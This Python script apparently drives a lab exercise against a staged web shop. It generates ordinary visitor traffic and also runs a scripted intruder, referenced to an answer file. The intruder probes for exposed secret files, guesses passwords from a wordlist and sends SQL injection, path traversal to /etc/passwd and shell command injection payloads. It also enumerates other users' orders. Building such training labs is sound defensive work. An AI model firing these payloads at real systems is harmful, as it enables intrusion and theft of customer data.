"""Talk to the lab shop: as normal visitors, or as the intruder of the staged attack."""

import json
import random
import sys
import time
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import Request, urlopen

SHOP = "http://proxy"


def ask(path: str, body: dict[str, str] | None = None, agent: str = "Mozilla/5.0", **headers: str) -> int:
    return fetch(path, body, agent, **headers)[0]


def fetch(path: str, body: dict[str, str] | None, agent: str, **headers: str) -> tuple[int, str]:
    data = json.dumps(body).encode() if body else None
    headers |= {"User-Agent": agent, "Content-Type": "application/json"}
    try:
        with urlopen(Request(SHOP + path, data, headers), timeout=10) as reply:
            return reply.status, reply.read().decode()
    except HTTPError as error:
        return error.code, ""


def visitors() -> None:
    random.seed(7)
    pages = ["/", "/about", "/api/products", "/api/products?search=lamp", "/files?name=prices.txt"]
    for turn in range(300):
        ask(random.choice(pages))
        if turn % 150 == 0:  # someone who mistypes a password once
            ask("/login", {"user": "tom", "password": "oops"})
        if turn % 50 == 0:
            ask("/api/orders/1007", Authorization="Bearer session-maria")
        time.sleep(random.uniform(0, 0.05))


def intruder() -> None:
    """The steps of answers.md. Prints whether each one worked."""
    tool = "python-requests/2.32"
    seen = [ask(path, agent=tool) for path in ("/.env", "/.git/config", "/backup.zip", "/admin")]
    print("exposed files:", "worked" if 200 in seen else "refused")
    words = ["123456", "password", "qwerty", "letmein", "maria1", "maria123", "welcome1", "shop2025"]
    words += ["summer2025", "iloveyou", "dragon", "sunshine", "sunshine1", "sunshine7"]
    tries = [ask("/login", {"user": "maria", "password": w}, tool) for w in words]
    print("password guessing:", "worked" if 200 in tries else "refused")
    query = quote("' UNION SELECT email, 1 FROM customers--")
    _, page = fetch(f"/api/products?search={query}", None, tool)
    print("database injection:", "customers read" if "@shop.example" in page else "no customers read")
    print("path traversal:", ask(f"/files?name={quote('../../etc/passwd')}", agent=tool))
    for command in ("id", "ls /shop"):
        print("command injection:", ask(f"/tools/ping?host={quote('1.1.1.1; ' + command)}", agent=tool))
    orders = [ask(f"/api/orders/{n}", agent=tool, Authorization="Bearer session-maria") for n in range(1000, 1120)]
    print("orders of others:", sum(code == 200 for n, code in enumerate(orders, 1000) if n % 7), "read")


if __name__ == "__main__":
    {"visitors": visitors, "intruder": intruder}[sys.argv[1]]()
